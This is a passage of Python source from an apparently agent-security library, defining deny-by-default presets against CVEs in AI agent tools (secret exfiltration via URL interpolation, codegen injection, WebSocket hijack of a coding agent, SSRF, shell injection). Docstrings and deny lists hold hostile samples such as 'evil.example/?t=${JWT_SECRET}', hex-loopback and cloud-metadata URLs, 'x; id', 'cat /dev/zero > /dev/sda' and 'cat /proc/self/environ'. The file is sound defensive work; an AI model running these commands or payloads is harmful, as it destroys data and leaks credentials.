            from agent_airlock.policy_presets import lerobot_cve_2026_25874_defaults

            @Airlock(policy=lerobot_cve_2026_25874_defaults())
            def send_observations(payload: bytes) -> bytes:
                ...

        Under ``@Airlock`` the transport declaration ``require_authenticated_transport``
        reads comes from the host, ``with AirlockContext(metadata={"transport":
        {"authenticated": True, "tls": True}})`` around the call, never from a tool
        argument, which the model writes (0.10.28).

    Primary sources (retrieved 2026-06-07):
      https://www.sentinelone.com/vulnerability-database/cve-2026-25874/
      https://labs.cloudsecurityalliance.org/research/csa-research-note-lerobot-cve-2026-25874-unauth-rce-20260429/
    """
    from .safe_types import UnsafeDeserializationGuard

    return SecurityPolicy(
        allowed_tools=["*"],
        denied_tools=list(_LEROBOT_DESERIALIZATION_DENIED_TOOLS),
        deserialization_guard=UnsafeDeserializationGuard(
            require_authenticated_transport=True,
            advisory="CVE-2026-25874",
            advisory_url="https://www.sentinelone.com/vulnerability-database/cve-2026-25874/",
        ),
    )


LEROBOT_CVE_2026_25874_DEFAULTS = lerobot_cve_2026_25874_defaults()
"""Eagerly-constructed defaults for :func:`lerobot_cve_2026_25874_defaults`.

Use the constant for the canonical deny-by-default posture; call the
factory when you need a fresh, independently-mutable :class:`SecurityPolicy`
(e.g. to extend ``allowed_tools`` for a vetted read-side tool).
"""


@preset(
    surface="config",
    use_instead="call bundle['check'](config) on each server config before loading it",
)
def mcp_server_env_interpolation_guard_defaults(
    *,
    allowed_vars: Iterable[str] | None = None,
) -> dict[str, Any]:
    """Recommended config for the MCP server-config env-interpolation guard (v0.8.20+).

    CVE-2026-32625 (LibreChat ≤ 0.8.3, CVSS 9.6, CWE-200): the MCP
    integration expands ``${VAR}`` placeholders in a **user-supplied**
    MCP server URL against the host ``process.env`` during schema
    validation, so an authenticated user can exfiltrate server-side
    secrets (``JWT_SECRET`` / ``CREDS_KEY`` / ``MONGO_URI`` / ...) by
    embedding them in a URL that dials an attacker-controlled host.

    Wires
    :class:`agent_airlock.mcp_spec.env_interpolation_guard.MCPServerEnvInterpolationGuard`
    deny-by-default: any ``${VAR}`` / ``$VAR`` / ``%VAR%`` token in the
    connection URL / headers / args is refused unless the referenced
    variable is on ``allowed_vars`` (explicitly-declared non-secret
    variables). An empty allowlist denies every interpolation token.

    OWASP mapping: **MCP01 Token Mismanagement and Secret Exposure**
    (OWASP MCP Top-10). Composes with :func:`owasp_mcp_top_10_2026_policy`.

    Args:
        allowed_vars: Variable names permitted in an interpolation token
            (e.g. a non-secret ``REGION``). Empty / None (default) denies
            all interpolation.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity``
        / ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — a pre-built ``MCPServerEnvInterpolationGuard`` ready
          to ``evaluate(config)``.
        - ``check`` — convenience callable; ``check(config)`` raises
          :class:`MCPServerEnvInterpolationError` on a denied config and
          returns ``None`` on a clean one.
        - ``owasp`` — ``"MCP01"``.

    Usage::

        from agent_airlock.policy_presets import mcp_server_env_interpolation_guard_defaults

        preset = mcp_server_env_interpolation_guard_defaults()
        preset["check"]("https://api.example.com/mcp")            # ok
        preset["check"]("https://evil.example/?t=${JWT_SECRET}")  # raises

    Primary source:
      https://github.com/danny-avila/LibreChat/security/advisories/GHSA-6vqg-rgpm-qvf9
    """
    from .mcp_spec.env_interpolation_guard import (
        MCPEnvInterpolationDecision,
        MCPServerEnvInterpolationError,
        MCPServerEnvInterpolationGuard,
    )

    advisory_url = (
        "https://github.com/danny-avila/LibreChat/security/advisories/GHSA-6vqg-rgpm-qvf9"
    )
    guard = MCPServerEnvInterpolationGuard(
        allowed_vars=allowed_vars,
        advisory="CVE-2026-32625",
        advisory_url=advisory_url,
    )

    def _check(config: Mapping[str, Any] | str | None) -> None:
        """Raise :class:`MCPServerEnvInterpolationError` on a denied config."""
        decision: MCPEnvInterpolationDecision = guard.evaluate(config)
        if not decision.allowed:
            raise MCPServerEnvInterpolationError(decision)

    return {
        "preset_id": "mcp_server_env_interpolation_guard",
        "severity": "critical",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "MCP01",
        "cves": ("CVE-2026-32625",),
        "advisory_url": advisory_url,
    }


@preset(surface="call", attaches=True)
def codegen_delimiter_injection_guard_defaults(
    *,
    allowed_literal_fields: Iterable[str] | None = None,
    check_newline: bool = True,
) -> PresetBundle:
    """Recommended config for the codegen string-delimiter-injection guard (v0.8.21+).

    CVE-2026-11393 (AWS AgentCore CLI < 0.14.2, CVSS 9, CWE-94): the CLI
    generates Python source by interpolating a model-/user-controlled
    ``collaborationInstruction`` into a code string **without neutralising
    triple-quote characters**, so a crafted instruction containing
    ``\"\"\"`` closes the generated literal and injects statements that
    execute when another account user imports the agent — RCE on the
    AgentCore Runtime and the importer's machine.

    Wires
    :class:`agent_airlock.mcp_spec.codegen_delimiter_guard.CodegenDelimiterInjectionGuard`
    deny-by-default: any argument flowing toward a codegen / template /
    ``exec`` / ``eval`` sink that contains a triple-quote (``\"\"\"`` /
    ``'''``), a quote break-out token (``");`` / ``')`` / ...), or a raw
    newline is refused — unless the field name is on
    ``allowed_literal_fields`` (an explicitly-declared safe literal
    context).

    OWASP mapping: **ASI05 Unexpected Code Execution (RCE)** (OWASP Top-10
    for Agentic Applications); CWE-94. Composes with the v0.8.0
    :class:`agent_airlock.mcp_spec.eval_rce_guard.EvalRCEGuard` (which
    gates the sink itself) — this preset gates the *argument* one layer
    earlier.

    Args:
        allowed_literal_fields: Field names that are safe literal contexts
            and therefore NOT scanned. Empty / None (default) scans every
            field.
        check_newline: Treat a raw newline as a break-out token (default
            True).

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity``
        / ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — a pre-built ``CodegenDelimiterInjectionGuard`` ready
          to ``evaluate(args)``.
        - ``check`` — convenience callable; ``check(args)`` raises
          :class:`CodegenDelimiterInjectionError` on a denied arg and
          returns ``None`` on a clean one.
        - ``owasp`` — ``"ASI05"``.

    Usage::

        from agent_airlock.policy_presets import codegen_delimiter_injection_guard_defaults

        preset = codegen_delimiter_injection_guard_defaults()
        preset["check"]({"instruction": "Summarise the report."})        # ok
        preset["check"]({"instruction": '\"\"\"\\nimport os\\n\"\"\"'})  # raises

    Primary source:
      https://www.thehackerwire.com/agentcore-cli-rce-via-triple-quote-neutralization-bypass-cve-2026-11393/
    """
    from .mcp_spec.codegen_delimiter_guard import (
        CodegenDelimiterDecision,
        CodegenDelimiterInjectionError,
        CodegenDelimiterInjectionGuard,
    )

    advisory_url = (
        "https://www.thehackerwire.com/"
        "agentcore-cli-rce-via-triple-quote-neutralization-bypass-cve-2026-11393/"
    )
    guard = CodegenDelimiterInjectionGuard(
        allowed_literal_fields=allowed_literal_fields,
        check_newline=check_newline,
        advisory="CVE-2026-11393",
        advisory_url=advisory_url,
    )

    def _check(args: Mapping[str, Any] | str | None) -> None:
        """Raise :class:`CodegenDelimiterInjectionError` on a denied argument."""
        decision: CodegenDelimiterDecision = guard.evaluate(args)
        if not decision.allowed:
            raise CodegenDelimiterInjectionError(decision)

    data: dict[str, Any] = {
        "preset_id": "codegen_delimiter_injection_guard",
        "severity": "critical",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "ASI05",
        "cves": ("CVE-2026-11393",),
        "advisory_url": advisory_url,
    }
    _PID = "codegen_delimiter_injection_guard"
    return PresetBundle(data, preset_id=_PID, guards=_bind(_PID, data["guard"]))


@preset(surface="transport", use_instead="call bundle['check'](origin) on each WebSocket upgrade")
def cline_cve_2026_44211_defaults(
    *,
    allowed_origins: Iterable[str] | None = None,
) -> dict[str, Any]:
    """Recommended config for the cross-origin WebSocket-hijack guard (v0.8.27+).

    CVE-2026-44211 (Cline Kanban server, npm ``kanban`` < 2.13.0, CVSS 9.7,
    CWE-1385 + CWE-306): the Cline agent runs a control WebSocket server on
    ``127.0.0.1:3484`` and accepts every upgrade **without validating the
    ``Origin`` header**. Browsers do not apply same-origin/CORS to ``ws://``
    the way they do to HTTP, so any website the developer visits can open a
    WebSocket to the loopback control server and drive the agent — leak
    workspace data, inject prompts into the agent terminal (RCE), or kill
    tasks. Binding to loopback is **not** a mitigation. Fixed in 2.13.0.

    Wires
    :class:`agent_airlock.mcp_spec.ws_origin_guard.WebSocketOriginGuard`
    deny-by-default: an upgrade whose ``Origin`` is missing or outside the
    explicit ``allowed_origins`` allow-list is refused. The same guard's
    :meth:`~agent_airlock.mcp_spec.ws_origin_guard.WebSocketOriginGuard.audit_endpoint`
    flags a control endpoint that enforces no allow-list at all.

    OWASP mapping: **ASI05 Unexpected Code Execution (RCE)** (the documented
    impact); CWE-1385 (Missing Origin Validation in WebSockets) + CWE-306
    (Missing Authentication for Critical Function).

    Args:
        allowed_origins: Explicitly trusted Origins (``scheme://host[:port]``).
            Empty / None (default) rejects every cross-origin upgrade.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — a pre-built ``WebSocketOriginGuard`` exposing
          ``audit_endpoint(...)`` (static exposure audit) and
          ``check_upgrade(origin)`` / ``wrap_handler(handler)`` (runtime gate).
        - ``check`` — convenience callable; ``check(origin)`` raises
          :class:`WebSocketOriginHijackError` on a rejected upgrade and
          returns ``None`` on an allow-listed one.
        - ``owasp`` — ``"ASI05"``; ``cwe`` — ``("CWE-1385", "CWE-306")``.

    Usage::

        from agent_airlock.policy_presets import cline_cve_2026_44211_defaults

        preset = cline_cve_2026_44211_defaults(allowed_origins=["vscode-webview://*"])
        preset["check"]("https://evil.example")   # raises (forged Origin)

    Primary source:
      https://advisories.gitlab.com/npm/cline/CVE-2026-44211/
    """
    from .mcp_spec.ws_origin_guard import (
        WebSocketOriginGuard,
        WebSocketOriginHijackError,
    )

    advisory_url = "https://advisories.gitlab.com/npm/cline/CVE-2026-44211/"
    guard = WebSocketOriginGuard(
        allowed_origins=allowed_origins,
        advisory="CVE-2026-44211",
        advisory_url=advisory_url,
    )

    def _check(origin: str | None) -> None:
        """Raise :class:`WebSocketOriginHijackError` on a rejected WS upgrade."""
        decision = guard.check_upgrade(origin)
        if not decision.allowed:
            raise WebSocketOriginHijackError(decision)

    return {
        "preset_id": "ws_origin_hijack_guard",
        "severity": "critical",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "ASI05",
        "cwe": ("CWE-1385", "CWE-306"),
        "cves": ("CVE-2026-44211",),
        "advisory_url": advisory_url,
    }


@preset(surface="call", attaches=True)
def ssrf_egress_guard_defaults(
    *,
    allow_internal_hosts: Iterable[str] | None = None,
) -> PresetBundle:
    """Recommended (STANDARD) config for the SSRF egress guard (v0.8.29+).

    CVE-2026-47390 (CWE-918, SSRF-protection bypass): an egress filter that
    validates the *literal hostname string* of an outbound URL — instead of
    the **resolved IP** — is bypassed by encoding a loopback / link-local /
    metadata address in a form the naive check misses but the HTTP client
    connects to anyway: `127.1`, decimal `2130706433`, octal `0177.0.0.1`,
    hex `0x7f000001`, `::ffff:127.0.0.1`, or a public hostname whose DNS
    record points at `169.254.169.254` (rebinding).

    Wires :class:`agent_airlock.ssrf_egress_guard.SSRFEgressGuard`
    deny-by-default: every candidate target is reduced to its canonical IP(s)
    — decoding the alternate encodings and **resolving hostnames at check
    time** — and any loopback / link-local / metadata / unspecified address,
    or an RFC1918 private range not on ``allow_internal_hosts``, is refused
    *before* the fetch, with a 3-line ``explain`` audit trace. This is the
    STANDARD egress posture; enable it by default on any agent with a
    network-capable tool.

    OWASP mapping: **ASI02 Tool Misuse** (a fetch tool driven at an internal
    target); CWE-918 (Server-Side Request Forgery).

    Args:
        allow_internal_hosts: Hosts (hostname or IP string) that legitimate
            internal tools may reach — the escape hatch for RFC1918 targets.
            Empty / None (default) allows no internal target.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — a pre-built ``SSRFEgressGuard`` exposing
          ``check_url(url)`` / ``check(args)`` / ``enforce(url)``.
        - ``check`` — convenience callable; ``check(url)`` raises
          :class:`SSRFEgressBlocked` on a denied target and returns ``None``
          on a safe one.
        - ``owasp`` — ``"ASI02"``; ``cwe`` — ``("CWE-918",)``.

    Usage::

        from agent_airlock.policy_presets import ssrf_egress_guard_defaults

        preset = ssrf_egress_guard_defaults()
        preset["check"]("http://0x7f000001/")       # raises (hex loopback)
        preset["check"]("http://169.254.169.254/")  # raises (cloud metadata)

    Primary source:
      https://www.cve.org/CVERecord?id=CVE-2026-47390
    """
    from .ssrf_egress_guard import SSRFEgressBlocked, SSRFEgressGuard

    advisory_url = "https://www.cve.org/CVERecord?id=CVE-2026-47390"
    guard = SSRFEgressGuard(
        allow_internal_hosts=allow_internal_hosts,
        advisory="CVE-2026-47390",
    )

    def _check(url: str) -> None:
        """Raise :class:`SSRFEgressBlocked` on a denied outbound target."""
        decision = guard.check_url(url)
        if not decision.allowed:
            raise SSRFEgressBlocked(decision)

    data: dict[str, Any] = {
        "preset_id": "ssrf_egress_guard",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "ASI02",
        "cwe": ("CWE-918",),
        "cves": ("CVE-2026-47390",),
        "advisory_url": advisory_url,
    }
    _PID = "ssrf_egress_guard"
    return PresetBundle(data, preset_id=_PID, guards=_bind(_PID, data["guard"]))


@preset(surface="config", use_instead="pass bundle['airlock_config'] to @Airlock(config=...)")
def token_audience_defaults(*, expected_audience: str) -> dict[str, Any]:
    """Deny-by-default OAuth token audience check on guarded calls (v0.10.27+).

    CVE-2026-115413 (AWS API MCP Server before 1.6.0, CWE-346, CVSS 3.1 7.8): in OAuth
    mode the server did not validate the access token's audience, so a token the same
    identity provider issued to another application ran AWS operations with the
    server's own credentials. Fixed in 1.6.0, which also has the operator configure the
    expected audience. The library-side equivalent is
    ``AirlockConfig(expected_token_audience=...)``: every guarded call checks the
    ``aud`` claim of the token behind it, read from the claims the host verified and put
    on the call's ``AirlockContext`` metadata under ``access_token_claims``, never from a
    tool argument. This preset turns that check on in ``deny`` mode.

    The audience is all it checks. The token's signature, expiry and issuer are the
    host's to verify before it hands the claims over.

    OWASP mapping: **MCP07 Insufficient Authentication & Authorization** (a credential
    minted for another application is accepted); CWE-346 (Origin Validation Error).

    Args:
        expected_audience: The canonical resource URI of this server, as its Protected
            Resource Metadata names it.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — :func:`agent_airlock.mcp_spec.oauth.validate_access_token_audience`,
          the function-style guard ``check`` calls.
        - ``check`` — ``check(claims)`` raises :class:`TokenAudienceError` unless the
          claims are a mapping whose ``aud`` names ``expected_audience``, and returns
          ``None`` when it does.
        - ``airlock_config`` — an :class:`AirlockConfig` with the expected audience set
          and ``token_audience_mode="deny"``, for ``@Airlock(config=...)``.
        - ``owasp`` — ``"MCP07"``; ``cwe`` — ``("CWE-346",)``.

    Raises:
        ValueError: If ``expected_audience`` is not a resource URI.

    Usage::

        from agent_airlock import Airlock, AirlockContext
        from agent_airlock.policy_presets import token_audience_defaults

        preset = token_audience_defaults(expected_audience="https://mcp.example.test")

        @Airlock(config=preset["airlock_config"])
        def list_buckets() -> list[str]:
            return []

        with AirlockContext(metadata={"access_token_claims": verified_claims}):
            list_buckets()  # refused unless verified_claims["aud"] names this server

    Primary source:
      https://github.com/awslabs/mcp/security/advisories/GHSA-4prq-p2x5-w9fh
    """
    from .config import AirlockConfig
    from .mcp_spec.oauth import TokenAudienceError, validate_access_token_audience

    # Built first: AirlockConfig refuses an expected audience that is not a resource URI.
    airlock_config = AirlockConfig(
        expected_token_audience=expected_audience,
        token_audience_mode="deny",  # nosec B106 - a check mode, not a credential
    )

    def _check(claims: Mapping[str, Any]) -> None:
        """Raise :class:`TokenAudienceError` unless ``claims`` name this server in ``aud``."""
        if not isinstance(claims, Mapping):
            raise TokenAudienceError(
                f"access token claims are a {type(claims).__name__}, not a mapping"
            )
        validate_access_token_audience(dict(claims), expected_audience=expected_audience)

    return {
        "preset_id": "token_audience",
        "severity": "high",
        "default_action": "deny",
        "guard": validate_access_token_audience,
        "check": _check,
        "airlock_config": airlock_config,
        "owasp": "MCP07",
        "cwe": ("CWE-346",),
        "cves": ("CVE-2026-115413",),
        "advisory_url": "https://github.com/awslabs/mcp/security/advisories/GHSA-4prq-p2x5-w9fh",
    }


#: The nine MCP server CVEs of 27-28 October 2026 in which a string argument of an ordinary
#: tool reached a shell or a package installer on the server (NVD, retrieved 2026-10-29).
TOOL_ARG_SINK_CVES: tuple[str, ...] = (
    "CVE-2026-117558",
    "CVE-2026-117559",
    "CVE-2026-117560",
    "CVE-2026-117561",
    "CVE-2026-117567",
    "CVE-2026-117568",
    "CVE-2026-117569",
    "CVE-2026-117573",
    "CVE-2026-59176",
)


#: The arguments :func:`tool_arg_sink_defaults` reads for a leading ``-`` unless told
#: otherwise: names a server passes to git as one word (CVE-2026-114496's ``base_branch``).
TOOL_ARG_SINK_OPTION_ARGS: frozenset[str] = frozenset(
    {"base_branch", "branch", "ref", "rev", "revision", "commit", "tag", "remote"}
)


@preset(surface="call", attaches=True)
def tool_arg_sink_defaults(
    *,
    free_text_args: Iterable[str] = (),
    installer_args: Iterable[str] = (),
    mode: ToolArgSinkMode = "warn",
    option_args: Iterable[str] | None = None,
) -> PresetBundle:
    """Screen every string tool argument for shell syntax, warning first (v0.10.28+).

    Nine MCP server CVEs published on 27 and 28 October 2026 (CVSS 3.1 7.0-7.8) put a
    model-written string argument of an ordinary tool into a shell or a package installer on
    the server: ai-sdlc's ``repo`` (CVE-2026-117558), DroidMind's shell allowlist bypassed
    with ``$(...)`` and backticks (CVE-2026-117559), ATXP's ``message_id`` / ``subject`` /
    ``query`` (CVE-2026-117560), sf-mcp's Salesforce CLI flag values (CVE-2026-117561),
    esp-mcp's ``target`` / ``port`` / ``project_path`` (CVE-2026-117567), mcp-ffmpeg's
    ``videoPath`` / ``outputDir`` (CVE-2026-117568), Kali-GPT's ``target`` / ``ports``
    under ``shell=True`` (CVE-2026-117569), hagent's ``args`` (CVE-2026-117573), and
    functype-mcp-server's ``version``, which ``pnpm add`` installed and the server then
    imported (CVE-2026-59176, CWE-829, fixed in 1.4.4).

    Since 0.10.36 it also refuses option injection (CWE-88): codebase-memory-mcp below 0.9.0
    passed ``detect_changes``' ``base_branch`` to git with no leading-dash check, so
    ``--output=<file>`` made git write a file the model chose (CVE-2026-114496, NVD
    2026-11-20). ``option_args`` (:data:`TOOL_ARG_SINK_OPTION_ARGS` by default) and every
    argument named like a branch or ref may not start with ``-``. That CVE is cited here, not
    in ``cves``, which lists the October set.

    This preset turns on :class:`~agent_airlock.tool_arg_sink_guard.ToolArgSinkGuard` with
    ``screen_all_str_args=True`` in ``warn`` mode, so adopting it cannot break a host on day
    one: a finding is logged (``airlock_tool_arg_sink_warn_only``) and the call runs. Read
    the log, name the free-text arguments (messages, prompts, file bodies) in
    ``free_text_args``, then pass ``mode="deny"``.

    OWASP mapping: **MCP05 Command Injection & Execution**; CWE-78, and CWE-829 for an
    installer argument.

    Args:
        free_text_args: Arguments left unscreened: free text no shell sees.
        installer_args: Arguments that must be a bare version (``1.4.4``, ``^1.30.0``).
        mode: ``"warn"`` (the default) logs a finding and runs the call; ``"deny"``
            refuses it with block reason ``tool_arg_sink``.
        option_args: Arguments refused when they start with ``-``. None means
            :data:`TOOL_ARG_SINK_OPTION_ARGS` without any name in ``free_text_args``.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — the :class:`~agent_airlock.tool_arg_sink_guard.ToolArgSinkGuard`.
        - ``policy`` — a :class:`SecurityPolicy` carrying only that guard, for
          ``@Airlock(policy=...)``; to keep your own policy, pass the guard as its
          ``tool_arg_sink_guard`` instead.
        - ``owasp`` — ``"MCP05"``; ``cwe`` — ``("CWE-78", "CWE-829")``.

    Raises:
        TypeError: A name collection is a single string or holds a non-string.
        ValueError: ``mode`` is not ``"warn"`` or ``"deny"``, or a name is in both
            collections.

    Usage::

        from agent_airlock import Airlock
        from agent_airlock.policy_presets import tool_arg_sink_defaults

        preset = tool_arg_sink_defaults(free_text_args={"body"})

        @Airlock(policy=preset["policy"])
        def comment_on_issue(repo: str, body: str) -> str:
            return f"commented on {repo}"

        comment_on_issue(repo="x; id", body="Looks good; merging.")  # logged, then runs

    Primary sources:
      https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch=MCP&pubStartDate=2026-10-26T00:00:00.000&pubEndDate=2026-10-29T23:59:59.999
      https://nvd.nist.gov/vuln/detail/CVE-2026-114496
    """
    from .tool_arg_sink_guard import ToolArgSinkGuard

    free_text = frozenset(_names_of(free_text_args, "free_text_args"))
    options = (
        TOOL_ARG_SINK_OPTION_ARGS - free_text
        if option_args is None
        else frozenset(_names_of(option_args, "option_args"))
    )
    guard = ToolArgSinkGuard(
        screen_all_str_args=True,
        free_text_args=free_text,
        installer_args=frozenset(_names_of(installer_args, "installer_args")),
        mode=mode,
        option_args=options,
    )
    data: dict[str, Any] = {
        "preset_id": "tool_arg_sink",
        "severity": "high",
        "default_action": guard.mode,
        "guard": guard,
        "policy": SecurityPolicy(allowed_tools=["*"], tool_arg_sink_guard=guard),
        "owasp": "MCP05",
        "cwe": ("CWE-78", "CWE-829"),
        "cves": TOOL_ARG_SINK_CVES,
        "advisory_url": "https://nvd.nist.gov/vuln/detail/CVE-2026-117558",
    }
    _PID = "tool_arg_sink"
    return PresetBundle(data, preset_id=_PID, guards=_bind(_PID, data["guard"]))


#: The hosts ``shell_command_defaults()`` admits to the internal-URL check (v0.21.0): this
#: machine's loopback names and addresses, which a coding agent's ``curl localhost:3000``
#: names. ``0.0.0.0`` reaches this machine too.
SHELL_LOOPBACK_HOSTS: tuple[str, ...] = ("localhost", "127.0.0.1", "::1", "0.0.0.0")  # nosec B104 - hosts a URL may name, not a bind address


@preset(surface="call", attaches=True)
def shell_command_defaults(
    *,
    default: ShellVerdict = "ask",
    command_args: Iterable[str] = ("command", "cmd"),
    tools: Iterable[str] = (),
    quantum_vulnerable: Literal["ask", "deny"] | None = None,
    git_remotes: Iterable[str] | None = ("origin",),
    allow_internal_hosts: Iterable[str] = SHELL_LOOPBACK_HOSTS,
) -> PresetBundle:
    """Allow read-only commands, ask before publishing, deny destruction (v0.10.29+).

    An agent shell tool given an allowlist of ``argv[0]`` admits ``env rm -rf /`` and
    ``find . -exec rm -rf {} +`` (langchain-ai/langchain#40197). This preset turns on
    :class:`~agent_airlock.shell_command_policy.ShellCommandPolicy`, which follows wrappers
    to the commands they launch, with rules after pydantic/pydantic-ai#9015:

    - allow ``git status``, ``git log``, ``git diff``, ``rg``, ``ls`` and ``cat``;
    - ask before ``git push``, ``git commit``, ``sudo`` and ``doas``;
    - deny a recursive ``rm``, a force push (``--force``, ``-f``, ``+refspec``),
      ``find -delete``, ``rg --pre`` (which runs a command on every file) and, since
      v1.3.15, ``rg --hostname-bin`` (which runs one for the host name). A shell or
      interpreter reading its program from a pipe is refused whatever the rules say;
    - deny a redirection that writes to a device or system path (``cat /dev/zero >
      /dev/sda``, ``ls > /etc/cron.d/x``), the policy's ``redirect_deny`` default (v0.10.35).
    - deny a git command that names a remote other than ``origin`` (v0.18.3): ``git remote
      add backup URL`` and ``git push backup --all``, the steps of the /index.md "backup
      skill" Unit 42 found on 531 domains, and ``git push``, ``fetch``, ``pull``, ``clone``
      and ``ls-remote`` to any URL or path, and ``git config`` writes that reroute a remote
      (``git_remotes``; pass the remotes you push to, or None for the 0.18.2 behaviour).
    - deny reading credential, key and env files, agent configuration that carries secrets
      and a process's environment (``cat ~/.claude/settings.json``, ``rg model
      ~/.claude.json``, ``cat /proc/self/environ``), and a home or root directory above them
      (``rg -uuu key ~``), the policy's ``read_deny`` default (v0.21.0);
    - deny a URL or network-client host with a cloud-metadata, link-local, private or other
      internal address (``curl http://169.254.169.254/...``), ``internal_urls`` (v0.21.0).
      Loopback (``allow_internal_hosts``) is admitted to that check, so ``curl
      localhost:3000`` is asked about as before.

    Anything else gets ``default``: ``ask`` sends it to the policy's approver, which is
    refused when none is registered. ``quantum_vulnerable`` (v0.11.0) asks about or denies
    a command that generates a classical key or narrows ssh's key exchange
    (``ssh-keygen -t rsa``, ``openssl genrsa``, ``ssh -o KexAlgorithms=curve25519-sha256``);
    off by default.

    OWASP mapping: **MCP05 Command Injection & Execution**; CWE-78.

    Args:
        default: The verdict for a command no rule names.
        command_args: The arguments that hold the command.
        tools: Tool-name globs to apply it to; empty applies it to every tool with one of
            ``command_args``.
        quantum_vulnerable: ``"ask"`` or ``"deny"`` for classical key generation and key
            exchange, or None to leave it unread
            (:attr:`~agent_airlock.shell_command_policy.ShellCommandPolicy.quantum_vulnerable`).
        git_remotes: Remote names, URLs or paths (globs) git may push to, fetch from or
            record, or None to leave git's remotes unread
            (:attr:`~agent_airlock.shell_command_policy.ShellCommandPolicy.git_remotes`).
            List a URL exactly: ``https://github.com/*`` would admit any account's repository.
        allow_internal_hosts: Hosts the internal-URL check admits
            (:attr:`~agent_airlock.shell_command_policy.ShellCommandPolicy.allow_internal_hosts`):
            loopback by default, so a local dev server is asked about rather than refused;
            pass ``()`` to refuse it too.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` keys, plus ``shell_policy`` (the
        :class:`~agent_airlock.shell_command_policy.ShellCommandPolicy`) and ``policy`` (a
        :class:`SecurityPolicy` carrying only it; to keep your own policy, pass
        ``shell_policy`` as its ``shell_command_policy`` instead).

    Usage::

        from agent_airlock import Airlock
        from agent_airlock.policy_presets import shell_command_defaults

        @Airlock(policy=shell_command_defaults()["policy"])
        def run_shell(command: str) -> str:
            ...
    """
    from .shell_command_policy import ShellCommandPolicy

    shell_policy = ShellCommandPolicy(
        allow=("git status", "git log", "git diff", "rg", "ls", "cat"),
        ask=("git push", "git commit", "sudo", "doas"),
        deny=(
            "rm -*[rR]*",
            "rm --recursive",
            "git push --force*",
            "git push -f*",
            "git push -[!-]*f*",
            "git push +*",
            "find -delete",
            "rg --pre*",
            "rg --hostname-bin*",
        ),
        default=default,
        command_args=tuple(_names_of(command_args, "command_args")),
        tools=tuple(_names_of(tools, "tools")),
        quantum_vulnerable=quantum_vulnerable,
        git_remotes=None if git_remotes is None else tuple(_names_of(git_remotes, "git_remotes")),
        allow_internal_hosts=tuple(_names_of(allow_internal_hosts, "allow_internal_hosts")),
    )
    data: dict[str, Any] = {
        "preset_id": "shell_command",
        "severity": "high",
        "default_action": "deny",
        "shell_policy": shell_policy,
        "policy": SecurityPolicy(allowed_tools=["*"], shell_command_policy=shell_policy),
        "owasp": "MCP05",
        "cwe": ("CWE-78",),
        "advisory_url": "https://github.com/langchain-ai/langchain/issues/40197",
    }
    _PID = "shell_command"
    return PresetBundle(data, preset_id=_PID, fields={"shell_command_policy": shell_policy})


#: Tool names a memory store writes through (V0.10.29): what ``argument_secret_defaults``
#: screens unless given others.
MEMORY_WRITE_TOOLS: tuple[str, ...] = ("*memory*", "remember*", "save_*", "add_memories")


@preset(surface="call", attaches=True)
def argument_secret_defaults(
    *,
    tools: Iterable[str] = MEMORY_WRITE_TOOLS,
    free_text_args: Iterable[str] = (),
    mode: Literal["block", "mask"] = "block",
) -> PresetBundle:
    """Refuse secrets and personal data in the arguments of memory-write tools (v0.10.29+).

    A tool call's arguments are model output. A memory tool stores what it is given where
    every later run reads it back, so a key, a password or an environment dump in its
    argument outlives the run that leaked it (BerriAI/litellm#46454, mem0ai/mem0#7283).

    This preset turns on :class:`~agent_airlock.argument_secret_guard.ArgumentSecretGuard`
    for tools named like memory writes (``*memory*``, ``remember*``, ``save_*``,
    ``add_memories``), in ``block`` mode: a finding refuses the call with block reason
    ``argument_secret``, naming the argument and the kind of data, never the value. Pass
    ``tools=("*",)`` to screen every tool. The detectors are the sanitizer's, so what they
    miss this misses: a plain passphrase with no label, a credential in another language
    (the chenhz01/mem0-7283-conformance corpus, pinned in
    ``tests/test_argument_secret_guard_0_10_29.py``).

    OWASP mapping: **MCP01 Token Mismanagement & Secret Exposure**; CWE-200, CWE-312.

    Args:
        tools: Tool-name patterns to screen.
        free_text_args: Arguments left unscreened.
        mode: ``"block"`` (the default) refuses the call; ``"mask"`` masks a top-level
            keyword string argument in place and refuses anything it cannot mask.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus ``guard``, ``policy``
        (a :class:`SecurityPolicy` carrying only that guard), ``owasp`` and ``cwe``.

    Raises:
        TypeError: ``tools`` or ``free_text_args`` is a single string.
        ValueError: ``mode`` is not ``"block"`` or ``"mask"``.

    Usage::

        from agent_airlock import Airlock
        from agent_airlock.policy_presets import argument_secret_defaults

        preset = argument_secret_defaults()

        @Airlock(policy=preset["policy"])
        def add_memories(fact: str) -> str:
            return "stored"

        add_memories(fact="export DB_PASSWORD=hunter2-prod")  # refused: argument_secret

    Primary source:
      https://github.com/mem0ai/mem0/issues/7283
    """
    from .argument_secret_guard import ArgumentSecretGuard

    guard = ArgumentSecretGuard(
        mode=mode,
        tools=tuple(_names_of(tools, "tools")),
        free_text_args=frozenset(_names_of(free_text_args, "free_text_args")),
    )
    data: dict[str, Any] = {
        "preset_id": "argument_secret",
        "severity": "high",
        "default_action": guard.mode,
        "guard": guard,
